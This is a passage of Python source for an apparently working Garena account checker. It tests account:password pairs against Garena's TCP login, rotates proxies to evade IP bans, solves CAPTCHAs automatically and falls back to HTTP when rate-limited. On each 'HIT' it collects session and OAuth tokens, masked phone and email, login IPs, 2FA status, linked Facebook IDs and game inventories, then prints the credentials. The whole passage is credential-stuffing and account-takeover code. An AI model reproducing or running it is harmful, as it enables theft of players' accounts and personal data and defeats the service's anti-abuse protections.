            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        redirect = fields[2].decode('utf-8') if 2 in fields else ''
        if not redirect:
            return {}
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        sess.get(redirect, allow_redirects=False, verify=False, timeout=5)
        if not sess.cookies:
            return {}
        resp2 = sess.get("https://kientuong.lienquan.garena.vn/api/player/get",
                         verify=False, timeout=5)
        if resp2.status_code == 200:
            player = resp2.json().get('player', {})
            import datetime
            reg_ts = player.get('registerTime')
            reg_str = datetime.datetime.fromtimestamp(reg_ts).strftime('%H:%M:%S %d-%m-%Y') if reg_ts else ''
            # Láº¥y rank tá»« kientuong (fallback cho weeklyreport)
            rank_str = ''
            for rf in ('rankName', 'rank_name', 'rank', 'tier', 'tierName'):
                v = player.get(rf)
                if v:
                    if isinstance(v, dict):
                        rank_str = (v.get('name') or v.get('rankName') or v.get('tierName') or '').strip()
                    elif isinstance(v, str) and v.strip():
                        rank_str = v.strip()
                    if rank_str:
                        break
            # Gá»™p nhiá»u shape ban payload Ä‘á»ƒ trĂ¡nh miss khi API Ä‘á»•i field.
            ban_payload = [
                player.get('banInfo'),
                player.get('punishInfo'),
                player.get('punishment'),
                {
                    'isBan': player.get('isBan'),
                    'isBanned': player.get('isBanned'),
                    'banned': player.get('banned'),
                    'ban': player.get('ban'),
                    'banStatus': player.get('banStatus'),
                    'status': player.get('status'),
                    'state': player.get('state'),
                    'endTime': player.get('endTime'),
                    'banEndTime': player.get('banEndTime'),
                    'unbanTime': player.get('unbanTime'),
                    'expireAt': player.get('expireAt'),
                    'expiredAt': player.get('expiredAt'),
                    'banTime': player.get('banTime'),
                }
            ]
            return {
                'level': player.get('level', 0),
                'register_time': reg_str,
                'banned': 'YES' if _is_banned_info(ban_payload) else 'NO',
                'rank': rank_str,
                '_raw_player': player,
            }
    except Exception:
        pass
    return {}

def _translate_aov_rank(rank_str: str) -> str:
    if not rank_str: return rank_str
    s = rank_str.lower()
    if 'à¸à¸£à¸­à¸™à¸‹à¹Œ' in s or 'bronze' in s or 'é’é…' in s: return 'Äá»“ng'
    if 'à¸‹à¸´à¸¥à¹€à¸§à¸­à¸£à¹Œ' in s or 'silver' in s or 'ç™½é€' in s: return 'Báº¡c'
    if 'à¹‚à¸à¸¥à¸”à¹Œ' in s or 'gold' in s or 'é»ƒé‡‘' in s: return 'VĂ ng'
    if 'à¹à¸à¸¥à¸—à¸´à¸™à¸±à¸¡' in s or 'platinum' in s or 'é‰‘é‡‘' in s: return 'Báº¡ch Kim'
    if 'à¹„à¸”à¸¡à¸­à¸™à¸”à¹Œ' in s or 'diamond' in s or 'é‘½çŸ³' in s: return 'Kim CÆ°Æ¡ng'
    if 'à¸„à¸­à¸¡à¸¡à¸²à¸™à¹€à¸”à¸­à¸£à¹Œ' in s or 'commander' in s or 'æ˜Ÿè€€' in s: return 'Tinh Anh'
    if 'à¸à¸¥à¸­à¹€à¸£à¸µà¸¢à¸ªà¸£à¸¹à¹€à¸¥à¸­à¸£à¹Œ' in s or 'glorious ruler' in s: return 'ThĂ¡ch Äáº¥u'
    if 'à¸‹à¸¹à¸à¸£à¸µà¸¡à¸„à¸­à¸™à¹€à¸„à¸§à¸­à¸£à¹Œà¹€à¸£à¸­à¸£à¹Œ' in s or 'supreme conqueror' in s or 'ç’€ç’¨å‚³èªª' in s: return 'Chiáº¿n TÆ°á»›ng'
    if 'à¸„à¸­à¸™à¹€à¸„à¸§à¸­à¸£à¹Œà¹€à¸£à¸­à¸£à¹Œ' in s or 'conqueror' in s or 'master' in s or 'æˆ°å ´å‚³èªª' in s: return 'Cao Thá»§'
    return rank_str

# â”€â”€ Core check â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_PROXY_ERRORS = (
    'Proxy closed connection',
    'Proxy CONNECT failed',
    'No connection could be made',
    'Connection dropped',
    'target machine actively refused',
    'A connection attempt failed',
    'connected party did not properly respond',
    'getaddrinfo failed',
    'Connection refused',
)

_TIMEOUT_ERRORS = ('timed out', 'TimeoutError')


def _is_proxy_error(detail: str) -> bool:
    if not detail:
        return False
    return any(err in detail for err in _PROXY_ERRORS)


def _is_timeout_error(detail: str) -> bool:
    if not detail:
        return False
    return any(err in detail for err in _TIMEOUT_ERRORS)


def _is_port_exhaustion(detail: str) -> bool:
    if not detail:
        return False
    return '10048' in detail or 'Only one usage' in detail


def _validate_hit(r: dict) -> bool:
    """Check if HIT result has essential info fields populated."""
    if not r.get('uid'):
        return False
    return bool(r.get('username') or r.get('region') or r.get('nickname'))


def check_login(account: str, password: str, timeout: int = 7, fetch_info: bool = False, proxy=None, debug: bool = False) -> dict:
    result = None
    proxy_fails = 0
    no_proxy_mode = (proxy is None and not _proxy_list)
    max_retries = 2 if no_proxy_mode else 4

    for _retry in range(max_retries):
        if proxy is None and _proxy_list:
            proxy = _next_proxy()

        result = _check_login_once(account, password, timeout, fetch_info, proxy, debug=debug)
        detail = result.get('detail', '')
        status = result.get('status', '')

        if status == 'HIT':
            return result
        if 'result=3' in detail:
            return result
        if 'result=101' in detail:
            return result

        if _is_port_exhaustion(detail):
            time.sleep(0.3)
            proxy = _next_proxy() if _proxy_list else None
            continue

        if status == 'TIMEOUT' and no_proxy_mode:
            result['status'] = 'PORT_BLOCKED'
            result['detail'] = 'Port 19000 bi chan (ISP/Garena ban IP). Dung proxy de bypass.'
            return result

        if status in ('ERROR', 'TIMEOUT') or _is_proxy_error(detail):
            proxy_fails += 1
            proxy = _next_proxy() if _proxy_list else None
            time.sleep(0.3)
            continue

        if detail == 'Empty LoginReply data':
            proxy = _next_proxy() if _proxy_list else None
            continue

        return result

    if result:
        if no_proxy_mode and result.get('status') == 'TIMEOUT':
            result['status'] = 'PORT_BLOCKED'
            result['detail'] = 'Port 19000 bi chan (ISP/Garena ban IP). Dung proxy de bypass.'
        elif proxy_fails >= 3:
            result['status'] = 'PROXY_FAIL'
            result['detail'] = f'proxy_error x{proxy_fails}'
    return result


def _check_login_once(account: str, password: str, timeout: int = 7, fetch_info: bool = False, proxy=None, debug: bool = False) -> dict:
    global _HOST_IP
    sock = None
    conn_slot_acquired = False
    dbg = {}
    try:
        host_ip = _resolve_host_ip()
        if proxy:
            _conn_sem.acquire()
            conn_slot_acquired = True
            sock = _connect_via_proxy(proxy, host_ip, PORT, timeout)
        else:
            # A warm socket is already connected and owns a semaphore slot.
            sock = _take_warm_socket(timeout)
            if sock is not None:
                conn_slot_acquired = True

            # Retry toi da 3 lan neu bi WinError 10048 (Windows het ephemeral port)
            for _attempt in range(3) if sock is None else ():
                try:
                    _conn_sem.acquire()
                    conn_slot_acquired = True
                    sock = _make_fast_socket(timeout)
                    sock.connect((host_ip, PORT))
                    break  # ket noi thanh cong
                except OSError as _e:
                    try: sock.close()
                    except: pass
                    sock = None
                    if conn_slot_acquired:
                        _conn_sem.release()
                        conn_slot_acquired = False
                    if getattr(_e, 'winerror', None) == 10048 and _attempt < 2:
                        time.sleep(0.5 * (_attempt + 1))
                        continue
                    raise

        # Step 1: CMD_LOGIN_PREPARE (256)
        rand_key  = os.urandom(16)
        prep_body = _build_login_prepare(account, rand_key)
        sock.sendall(_build_frame(CMD_LOGIN_PREPARE, prep_body))

        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN_PREPARE, max_tries=5)
        result_code = hdr.get(5, 0)
        if debug:
            dbg.update({
                "prepare_result": result_code,
                "prepare_body_len": len(body) if body else 0,
            })
        if result_code != 0:
            # Ănh xáº¡ mĂ£ lá»—i tá»« GxxData.Constant.Result (login/d.java AnonymousClass8)
            # 1=ERROR_AUTH(sai pass), 2=ACCOUNT_NOT_EXIST, 3=ERROR_CAPTCHA(rate-limit),
            # 4=ERROR_AUTH_USER_BAN, 5=ERROR_AUTH_SECURITY_BAN
            
            if result_code == 3:
                # Thu giai CAPTCHA tu dong bang ddddocr truoc khi fallback HTTP
                # Cho phep thu giai toi da 3 lan voi anh moi moi lan
                for attempt_solve in range(3):
                    ckey, ctext = _solve_garena_captcha(proxy_dict=_get_http_proxies(proxy))
                    if ckey and ctext:
                        # Garena CAPTCHA thuong 5-6 ky tu. Neu ddddocr tra ve qua ngan (<5), bo qua lay anh khac.
                        if len(ctext) < 5:
                            if debug:
                                dbg[f"tcp_captcha_attempt_{attempt_solve}_short"] = ctext
                            continue
                            
                        if debug: dbg[f"tcp_captcha_solve_attempt_{attempt_solve}"] = ctext
                        
                        # Gui lai LOGIN_PREPARE voi captcha
                        prep_body = _build_login_prepare(account, rand_key, captcha_key=ckey, captcha=ctext)
                        sock.sendall(_build_frame(CMD_LOGIN_PREPARE, prep_body))
                        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN_PREPARE, max_tries=5)
                        result_code = hdr.get(5, 0)
                        
                        if debug: dbg[f"tcp_captcha_solve_result_{attempt_solve}"] = result_code
                        
                        if result_code == 0:
                            break # Thanh cong!
                        elif result_code != 3:
                            break # Loi khac (sai pass, ban, v.v.) -> thoat de xu ly ben duoi
                    else:
                        break # Khong lay duoc anh hoac loi OCR -> thoat
                
                # Neu thanh cong (result=0), tiep tuc luong binh thuong vao Step 2
                # Neu van failure (!=0), se thuc hien fallback HTTP ben duoi

            if result_code != 0:
                http_r = {}
                if result_code == 3 and HAS_REQUESTS:
                    # CAPTCHA/rate-limit â†’ thá»­ fallback qua HTTP API
                    if debug:
                        dbg["prepare_captcha_fallback"] = True
                    http_r = _http_login_garena(account, password, proxy=proxy, timeout=timeout)
                    if 'access_token' in http_r:
                        out = {
                            "account": account, "password": password,
                            "status": "HIT", "_login_method": "http",
                            "aov_token": http_r["access_token"],
                        }
                        if debug:
                            dbg["http_fallback_ok"] = True
                            out["debug"] = dbg
                        return out
                    err_code = http_r.get('error_code', '')
                    if err_code in ('invalid_grant', 'access_denied'):
                        out = {"account": account, "password": password,
                               "status": "INVALID", "detail": f"CAPTCHA+HTTP sai máº­t kháº©u ({err_code})"}
                    elif err_code == 'account_not_exist':
                        out = {"account": account, "password": password,
                               "status": "NOT_FOUND", "detail": "CAPTCHA+HTTP khĂ´ng tĂ¬m tháº¥y account"}
                    else:
                        out = {"account": account, "password": password,
                               "status": "CAPTCHA", "detail": f"TCP_CAPTCHA HTTP_ERR={http_r.get('error','')}"}
                    if debug:
                        dbg["http_fallback_err"] = http_r
                        out["debug"] = dbg
                    return out

                # CĂ¡c loi khac (sai pass, ban, khong tim thay, ...)
                status_map = {
                    1: ("INVALID",    f"WRONG_PASSWORD result={result_code}"),
                    2: ("NOT_FOUND",  f"ACCOUNT_NOT_EXIST result={result_code}"),
                    3: ("CAPTCHA",    f"PREPARE_CAPTCHA result={result_code}"),
                    4: ("BANNED",     f"USER_BANNED result={result_code}"),
                    5: ("SEC_BANNED", f"SECURITY_BANNED result={result_code}"),
                }
                status, detail = status_map.get(result_code, ("MISS", f"PREPARE_FAIL result={result_code}"))
                out = {"account": account, "password": password, "status": status, "detail": detail}
                if debug:
                    out["debug"] = dbg
                return out

            # result_code == 0: CAPTCHA da giai thanh cong hoac khong bi CAPTCHA â†’ tiep tuc Step 2

        prep_reply = _proto_decode(body)
        reply_key  = prep_reply.get(1, b'')
        reply_data = prep_reply.get(2, b'')
        if debug:
            dbg.update({
                "prepare_has_key": bool(reply_key),
                "prepare_has_data": bool(reply_data),
                "prepare_key_len": len(reply_key) if isinstance(reply_key, (bytes, bytearray)) else 0,
                "prepare_data_len": len(reply_data) if isinstance(reply_data, (bytes, bytearray)) else 0,
            })
        if not reply_key or not reply_data:
            out = {"account": account, "password": password,
                   "status": "ERROR", "detail": "Empty LoginPrepareReply"}
            if debug:
                out["debug"] = dbg
            return out

        prep_data   = _proto_decode(xtea_decrypt(reply_data, reply_key))
        salt        = prep_data.get(1, b'')
        verify_code = prep_data.get(2, b'')
        salt        = salt.decode('utf-8')        if isinstance(salt,        bytes) else salt
        verify_code = verify_code.decode('utf-8') if isinstance(verify_code, bytes) else verify_code
        if debug:
            dbg.update({
                "salt_len": len(salt) if isinstance(salt, str) else 0,
                "verify_len": len(verify_code) if isinstance(verify_code, str) else 0,
            })

        # Step 2: CMD_LOGIN (257)
        login_body, xtea_key = _build_login(account, password, salt, verify_code)
        sock.sendall(_build_frame(CMD_LOGIN, login_body))

        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN, max_tries=5)
        result_code = hdr.get(5, 0)
        if debug:
            dbg.update({
                "login_result": result_code,
                "login_body_len": len(body) if body else 0,
            })
        if result_code != 0:
            out = {"account": account, "password": password,
                   "status": "INVALID", "detail": f"LOGIN_FAIL result={result_code}"}
            if debug:
                out["debug"] = dbg
            return out

        login_reply = _proto_decode(body)
        enc_reply   = login_reply.get(1, b'')
        if debug:
            dbg.update({
                "login_has_enc": bool(enc_reply),
                "login_enc_len": len(enc_reply) if isinstance(enc_reply, (bytes, bytearray)) else 0,
            })
        if not enc_reply:
            out = {"account": account, "password": password,
                   "status": "ERROR", "detail": "Empty LoginReply data"}
            if debug:
                out["debug"] = dbg
            return out

        reply_decoded = _proto_decode(xtea_decrypt(enc_reply, xtea_key))
        uid           = reply_decoded.get(1, 0)
        session_key   = reply_decoded.get(2, b'')
        if debug:
            dbg.update({
                "uid": uid,
                "session_key_len": len(session_key) if isinstance(session_key, (bytes, bytearray)) else 0,
            })

        if not uid:
            out = {"account": account, "password": password,
                   "status": "ERROR", "detail": "UID=0 in reply"}
            if debug:
                out["debug"] = dbg
            return out

        result = {
            "account": account, "password": password, "status": "HIT",
            "uid": uid,
            "session_key": session_key.hex() if isinstance(session_key, bytes) else "",
        }
        if debug:
            result["debug"] = dbg

        # â”€â”€ Post-login: fetch extra info â”€â”€
        if fetch_info and isinstance(session_key, bytes) and len(session_key) == 16:
            import datetime as _dt

            # â”€â”€ Phase 1: TCP commands (sequential, same socket) â”€â”€
            # HTTP tasks are submitted to the shared pool as soon as their tokens are
            # ready, so they execute in parallel while the TCP sequence continues.
            login_info = _fetch_login_info(sock, session_key)
            result.update({
                "region":     login_info.get('region', ''),
                "shells":     login_info.get('shells', 0),
                "topup_time": login_info.get('topup_time', 0),
            })
            ll = login_info.get('last_login', 0)
            if ll:
                result['last_login'] = _dt.datetime.fromtimestamp(ll).strftime('%Y-%m-%d %H:%M:%S')
            ct = login_info.get('created_time', 0)
            if ct:
                result['garena_created'] = _dt.datetime.fromtimestamp(ct).strftime('%H:%M:%S %d-%m-%Y')
            if login_info.get('fb_uid_login'):
                result['fb_uid'] = login_info['fb_uid_login']
            if login_info.get('fb_link_time'):
                result['fb_link_time'] = _dt.datetime.fromtimestamp(login_info['fb_link_time']).strftime('%d-%m-%Y')
            if login_info.get('last_session_ip'):
                result['last_session_ip'] = login_info['last_session_ip']
            if login_info.get('last_session_country'):
                result['last_session_country'] = login_info['last_session_country']
            if login_info.get('last_session_time'):
                result['last_session_time'] = _dt.datetime.fromtimestamp(login_info['last_session_time']).strftime('%d-%m-%Y %H:%M')

            basic = _fetch_user_basic(sock, uid, session_key)
            result.update({
                "username": basic.get('username', ''),
                "nickname": basic.get('nickname', ''),
            })

            acct = _fetch_account_info(sock, session_key)
            result.update({
                "password_set":    acct.get('password_set', False),
                "email_verified":  acct.get('email_verified', False),
                "mobile_bound":    acct.get('mobile_bound', False),
                "account_secured": acct.get('account_secured', False),
            })

            fb = _fetch_fb_info(sock, session_key)
            result['fb_linked'] = fb.get('fb_linked', False)

            sso = _fetch_sso_key(sock, session_key)
            sso_key = sso.get('sso_key', '')
            result['sso_key'] = sso_key

            _pool = _ensure_http_pool()
            _futs = {}
            if sso_key:
                _futs['acct_sec'] = _pool.submit(_fetch_account_security, sso_key, proxy)
                _futs['uac']      = _pool.submit(_fetch_uac_country, sso_key, proxy)

            tok = _fetch_session_token(sock, session_key)
            session_token = tok.get('session_token', '')
            result['session_token'] = session_token
            http_key = session_token or sso_key
            if http_key:
                _futs['rg'] = _pool.submit(_fetch_recent_games, http_key, proxy)

            # AoV OAuth token (for weekly/aov_info HTTP APIs)
            oauth = _fetch_oauth_token(sock, session_key, LIEN_QUAN_APP_ID)
            aov_token = oauth.get('access_token', '')
            if aov_token:
                result['aov_access_token'] = aov_token
            # AoV redirect URL (code flow) for sale.lienquan.garena.vn
            sale_redirect = _get_app_redirect_url(sock, session_key,
                                                   "https://sale.lienquan.garena.vn/login/callback")
            region = result.get("region", "VN") or "VN"
            kt = {}
            if aov_token:
                _futs['weekly']   = _pool.submit(_fetch_weekly_profile, aov_token, proxy)
                _futs['aov_info'] = _pool.submit(_fetch_aov_user_info, aov_token, region, proxy)
                # _fetch_kientuong_player uses sock for TCP then does HTTP internally
                kt = _fetch_kientuong_player(sock, session_key, proxy=proxy)
            if sale_redirect:
                _futs['skins'] = _pool.submit(_fetch_sale_skins, sale_redirect, proxy)

            # â”€â”€ RoV Thailand: termgame roles + skin via TCP token â”€â”€
            if sso_key:
                _futs['rov_th'] = _pool.submit(_fetch_rov_th_via_termgame, sso_key, proxy)
            # Fetch ROV TH access_token via TCP for skin check
            rov_oauth = _fetch_oauth_token(sock, session_key, ROV_TH_APP_ID)
            rov_token = rov_oauth.get('access_token', '')
            if rov_token:
                _futs['rov_skins'] = _pool.submit(_fetch_sale_skins, rov_token, proxy)

            fc_oauth = _fetch_oauth_token(sock, session_key, FC_MOBILE_VN_APP_ID)
            fc_token = fc_oauth.get("access_token", "")
            if fc_token:
                _futs['fc_info'] = _pool.submit(_fetch_fc_mobile_vn_user_info, fc_token, region, proxy)
                _futs['fc_me']   = _pool.submit(_fetch_fcmobile_me_from_access_token, fc_token, proxy)
                if sso_key:
                    _futs['fc_sso_pm'] = _pool.submit(_fetch_fc_prefill_via_sso, sso_key, proxy)

            # â”€â”€ Delta Force via playerinfinite.com â”€â”€
            if sso_key:
                _futs['df'] = _pool.submit(_fetch_delta_force_info, sso_key, proxy)

            # â”€â”€ Phase 2: Collect all HTTP results (already running in background) â”€â”€
            _hr = {}
            for _k, _f in _futs.items():
                try:
                    _t = 10 if _k == 'acct_sec' else (25 if _k == 'df' else 6)
                    _hr[_k] = _f.result(timeout=_t)
                except Exception:
                    _hr[_k] = {}

            # Account security info from account.garena.com
            acct_sec = _hr.get('acct_sec') or {}
            result['_acct_sec_ok'] = bool(acct_sec)
            if acct_sec:
                result['masked_phone'] = acct_sec.get('masked_phone', '')
                result['masked_email'] = acct_sec.get('masked_email', '')
                result['email_v'] = acct_sec.get('email_v', 0)
                result['idcard'] = acct_sec.get('idcard', '')
                result['authenticator_enable'] = acct_sec.get('authenticator_enable', 0)
                result['two_step_verify'] = acct_sec.get('two_step_verify', 0)
                if acct_sec.get('country_code'):
                    result['country_code'] = str(acct_sec.get('country_code', '')).strip()
                if acct_sec.get('acc_country'):
                    result['acc_country'] = str(acct_sec.get('acc_country', '')).strip()
                if acct_sec.get('country'):
                    result['country'] = acct_sec.get('country', '')
                if acct_sec.get('fb_connected'):
                    result['fb_linked'] = True
                if acct_sec.get('fb_account'):
                    result['fb_account_name'] = acct_sec['fb_account']
                result['suspicious'] = int(acct_sec.get('suspicious', 0) or 0)
                if acct_sec.get('login_history'):
                    result['login_history'] = acct_sec['login_history']
                if acct_sec.get('sensitive_ops'):
                    result['sensitive_ops'] = acct_sec['sensitive_ops']
                if acct_sec.get('init_ip'):
                    result['init_ip'] = acct_sec['init_ip']

            rg = _hr.get('rg')
            if rg:
                result['recent_games'] = rg

            cc = (result.get('country_code') or "").strip()
            if not cc:
                mp = (result.get("masked_phone") or "").strip()
                mcc = re.match(r"^\+(\d{1,4})\b", mp)
                if mcc:
                    cc = mcc.group(1)
                    result["country_code"] = cc

            # UAC (shop.sg) â€” chá»‰ bá»• sung acc_country khi API chÆ°a cĂ³; khĂ´ng Ă©p Ä‘Ă¨ MCC/SÄT
            uac_country = _hr.get('uac') or ""
            if uac_country and not (result.get("acc_country") or "").strip():
                result["acc_country"] = uac_country

            country_from_init = ""
            try:
                _ci = result.get("country")
                if isinstance(_ci, str) and _ci.strip():
                    country_from_init = _ci.strip()
            except Exception:
                pass

            acc_raw = (result.get("acc_country") or "").strip()
            # Æ¯u tiĂªn: MCC (country_code / SÄT) â†’ acc_country â†’ tĂªn country (account init) â†’ UAC â†’ region
            _country_candidates = [cc, acc_raw, country_from_init, uac_country,
                                   (result.get('region', '') or '').strip().upper()]
            _resolved = "UNKNOWN"
            for _raw in _country_candidates:
                if not _raw:
                    continue
                _n = _normalize_country(_raw)
                if _n and _n != "UNKNOWN":
                    _resolved = _n
                    break
            result["country"] = _resolved

            # â”€â”€ LiĂªn QuĂ¢n (AOV) skin check â”€â”€
            if aov_token:
                skins = _hr.get('skins')
                if skins:
                    result['aov_skins'] = skins
                    if skins.get('item_history'):
                        result['aov_item_history'] = skins['item_history']

                weekly = _hr.get('weekly') or {}
                if weekly:
                    result['aov_name'] = weekly.get('name', '')
                    result['aov_rank_id'] = weekly.get('rank_id')
                    rank_base = (weekly.get('rank') or '').strip()
                    if rank_base:
                        # KhĂ´ng giá»¯/hiá»ƒn thá»‹ sá»‘ sao náº¿u API nhĂºng sá»‘ á»Ÿ cuá»‘i rank.
                        result['aov_rank'] = re.sub(r'\s*\d+$', '', rank_base).strip()

                if kt:
                    result['aov_level']    = kt.get('level', 0)
                    result['aov_reg_time'] = kt.get('register_time', '')
                    result['aov_banned']   = 'YES' if _is_yes(kt.get('banned', 'NO')) else 'NO'
                    kt_rank = (kt.get('rank') or '').strip()
                    if not result.get('aov_rank') and kt_rank:
                        result['aov_rank'] = re.sub(r'\s*\d+$', '', kt_rank).strip()
                        result['aov_rank_source'] = 'kientuong'
                    result['_kt_player'] = kt.get('_raw_player', {})

                aov_info = _hr.get('aov_info') or {}
                result["aov_user_info"] = aov_info
                try:
                    if isinstance(aov_info, dict):
                        result["aov_prefill_mobile"] = ((aov_info.get("data") or {}).get("prefill_mobile") or "").strip()
                except Exception:
                    pass

            # â”€â”€ RoV TH skin check (same sale engine, TCP ROV token) â”€â”€
            if rov_token:
                rov_skins = _hr.get('rov_skins') or {}
                if rov_skins and (rov_skins.get('total_skins') or rov_skins.get('cp')):
                    result['rov_skins'] = rov_skins

            # â”€â”€ RoV Thailand merge from termgame.com flow â”€â”€
            rov_th = _hr.get('rov_th') or {}
            if rov_th:
                result['rov_th'] = rov_th
                if rov_th.get('uac') and not result.get('country_code'):
                    result['country_code'] = rov_th.get('uac')
                # Real in-game name = rov_role_name when it differs from termgame username.
                # (role_id may be 0 for accounts that have played but never topped up.)
                rov_name = (rov_th.get('rov_role_name') or '').strip()
                tg_user  = (rov_th.get('tg_username')   or '').strip()
                has_real_name = rov_name and rov_name != tg_user
                if (rov_th.get('has_rov_role') or has_real_name) and not (result.get('aov_name') or '').strip():
                    result['aov_name'] = rov_name
                # AoV VN server from termgame
                if rov_th.get('aov_server'):
                    result['aov_server'] = rov_th['aov_server']
                    result['aov_server_id'] = rov_th.get('aov_server_id', 0)
                if rov_th.get('aov_tg_name') and not (result.get('aov_name') or '').strip():
                    result['aov_name'] = rov_th['aov_tg_name']
                # Propagate RoV TH fields to top-level result for display
                if rov_th.get('rov_role_name'):
                    result['rov_name']        = rov_th['rov_role_name']
                    result['rov_server']      = rov_th.get('rov_server', '')
                    result['rov_server_id']   = rov_th.get('rov_server_id', 0)
                    result['rov_role_id']     = rov_th.get('rov_role_id', 0)
                    result['rov_open_id']     = rov_th.get('rov_open_id', '')
                    result['has_rov_role']    = rov_th.get('has_rov_role', False)
                # Always carry shells (TH equivalent of QH); only override if VN gave nothing.
                cur_qh = ((result.get('aov_skins') or {}).get('cp', 0) or 0)
                if rov_th.get('shells') and not cur_qh:
                    result.setdefault('aov_skins', {})['cp'] = rov_th.get('shells')
                # display_mobile_no from termgame as fallback phone
                tg_mob = (rov_th.get('tg_display_mobile') or '').strip()
                if tg_mob and not (result.get('masked_phone') or '').strip():
                    result['masked_phone'] = tg_mob
                if rov_th.get('tg_is_verified'):
                    result['garena_verified'] = True

            if fc_token:
                result["fc_mobile_vn_access_token"] = fc_token
                fc_info = _hr.get('fc_info') or {}
                result["fc_mobile_vn_user_info"] = fc_info
                try:
                    if isinstance(fc_info, dict):
                        result["fcmobile_prefill_mobile"] = ((fc_info.get("data") or {}).get("prefill_mobile") or "").strip()
                except Exception:
                    pass

                sso_pm = (_hr.get('fc_sso_pm') or '').strip()
                if sso_pm:
                    result["fcmobile_prefill_mobile"] = sso_pm
                    if "*" not in sso_pm:
                        result["aov_prefill_mobile"] = sso_pm
                fm = _hr.get('fc_me') or {}
                if fm:
                    result["fcmobile_web_host"] = fm.get("host")
                    result["ss_fcm"]            = fm.get("ss_fcm")
                    result["fcmobile_user"]     = fm.get("user") or {}
                    result["fcmobile_ovr"]      = fm.get("ovr")
                    result["fcmobile_uid"]      = fm.get("uid")
                    result["fcmobile_name"]     = fm.get("name")
                    result["fcmobile_rankTCN"]  = fm.get("rankTCN")
                    result["fcmobile_rankDDC"]  = fm.get("rankDDC")
                    result["fcmobile_rankDGL"]  = fm.get("rankDGL")
                    result["fcmobile_point"]    = fm.get("point")

            # â”€â”€ Delta Force merge â”€â”€
            df = _hr.get('df') or {}
            if df:
                result['delta_force'] = df
                if df.get('df_has_data'):
                    result['df_nickname'] = df.get('df_nickname', '')
                    result['df_level'] = df.get('df_level', 0)
                    result['df_rank'] = df.get('df_rank', '')
                    result['df_matches'] = df.get('df_matches', 0)
                    result['df_wins'] = df.get('df_wins', 0)
                    result['df_kd'] = df.get('df_kd', '')
                    result['df_uid_game'] = df.get('df_uid_game', '')

        if result.get("aov_rank"):
            # Chá»‰ giá»¯ tĂªn rank, bá» sá»‘ sao.
            base_r = re.sub(r'\s*\d+$', '', result["aov_rank"]).strip()
            result["aov_rank"] = _translate_aov_rank(base_r)

        return result

    except socket.timeout:
        timed_out_ip = _HOST_IP
        with _HOST_IP_lock:
            _HOST_IP = None
        out = {
            "account": account,
            "password": password,
            "status": "TIMEOUT",
            "detail": f"Socket timeout to {HOST}:{PORT} (ip={timed_out_ip or 'unknown'})",
        }
        if debug:
            out["debug"] = dbg
        return out
    except Exception as exc:
        out = {"account": account, "password": password, "status": "ERROR", "detail": str(exc)}
        if debug:
            out["debug"] = dbg
        return out
    finally:
        if sock:
            try: sock.close()
            except: pass
        if conn_slot_acquired:
            _conn_sem.release()  # tra lai slot cho thread khac

# â”€â”€ Pretty printer â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _print_hit_box(r: dict):
    """Print a highlighted HIT box in the CMD with all key info."""
    sk = r.get('aov_skins') or {}
    sep = _c(C.CYAN, 'â”€' * 62)
    top = _c(C.BG_GREEN + C.BOLD + C.WHITE, '  âœ”  HIT FOUND  âœ”  '.center(62))
    print(f"\n{top}")
    print(sep)

    def row(label: str, value: str, color: str = C.WHITE):
        lbl = _c(C.YELLOW, f"  â–º {label:<18}")
        val = _c(color, value)
        print(f"{lbl}{val}")

    acc = r.get('account', '')
    pw  = r.get('password', '')
    row("Account",  f"{acc}:{pw}", C.CYAN + C.BOLD)
    row("UID",      str(r.get('uid', '')))
    if r.get('nickname'):
        row("Nickname",  r['nickname'], C.MAGENTA)
    if r.get('aov_name'):
        row("LQ Name",   r['aov_name'], C.MAGENTA)

    ctry = (r.get('country') or '').strip()
    reg  = (r.get('region')  or '').strip()
    if ctry:
        row("Country",  ctry, C.GREEN)
    if reg:
        row("Region",   reg)

    # Get best available phone
    _full_phone = (r.get('aov_prefill_mobile') or '').strip() or \
                  (r.get('fcmobile_prefill_mobile') or '').strip()
    _show_phone = _full_phone or (r.get('masked_phone') or '').strip()
    
    if _show_phone:
        mob_str = _c(C.GREEN, f"YES [{_show_phone}]")
    else:
        mob_str = _c(C.GREEN, 'YES') if r.get('mobile_bound') else _c(C.RED, 'NO')
        
    masked_email = (r.get('masked_email') or '').strip()
    if masked_email:
        mail_str = _c(C.GREEN, f"YES [{masked_email}]")
    else:
        mail_str = _c(C.GREEN, 'YES') if r.get('email_verified') or r.get('email_v') else _c(C.RED, 'NO')

    _fb_uid = (r.get('fb_uid') or r.get('fb_uid_login') or '').strip()
    fb_str   = _c(C.GREEN, f'YES [{_fb_uid}]') if r.get('fb_linked') and _fb_uid else \
               _c(C.GREEN, 'YES') if r.get('fb_linked') else _c(C.RED, 'NO')
    cccd_str = _c(C.GREEN, 'YES') if (r.get('idcard') or '').replace('*','') else _c(C.RED, 'NO')
    auth_str = _c(C.GREEN, 'YES') if (r.get('authenticator_enable') or r.get('two_step_verify')) else _c(C.RED, 'NO')
    ban_raw  = r.get('aov_banned', 'NO')
    ban_str  = _c(C.RED, 'BAN') if _is_yes(ban_raw) else _c(C.GREEN, 'OK')
    print(f"  {_c(C.YELLOW, 'â–º Security          ')}SÄT:{mob_str}  Mail:{mail_str}  FB:{fb_str}  CCCD:{cccd_str}  2FA:{auth_str}  BAN:{ban_str}")

    shells = r.get('shells', 0)
    if shells:
        row("SĂ²",       str(shells), C.YELLOW)
    _sess_ip  = (r.get('last_session_ip') or '').strip()
